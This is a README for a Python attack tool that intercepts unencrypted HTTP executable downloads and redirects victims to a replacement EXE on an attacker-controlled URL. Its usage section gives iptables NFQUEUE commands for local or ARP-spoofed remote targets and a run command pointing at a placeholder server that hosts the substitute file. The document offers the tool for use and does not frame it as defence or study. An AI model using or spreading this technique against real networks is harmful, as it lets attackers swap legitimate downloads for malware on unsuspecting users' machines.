# Replace Download

A Python 3 tool that intercepts HTTP EXE download responses and replaces them with a redirect to a custom file URL.

## Requirements

```
pip install -r requirements.txt
```

## Usage

Set up the iptables rule first:

```bash
# For a remote target (after ARP spoofing):
sudo iptables -I FORWARD -j NFQUEUE --queue-num 0

# For local machine:
sudo iptables -I OUTPUT -j NFQUEUE --queue-num 0
```

Then run:

```bash
sudo python3 replace_download.py -u http://your-server.com/replacement.exe
```

| Argument | Description |
|---|---|
| `-u`, `--url` | Replacement file URL |

## Cleanup

```bash
sudo iptables --flush
```

## Notes

- Must be run as root (`sudo`)
- Only affects unencrypted HTTP (port 80)
- Linux only
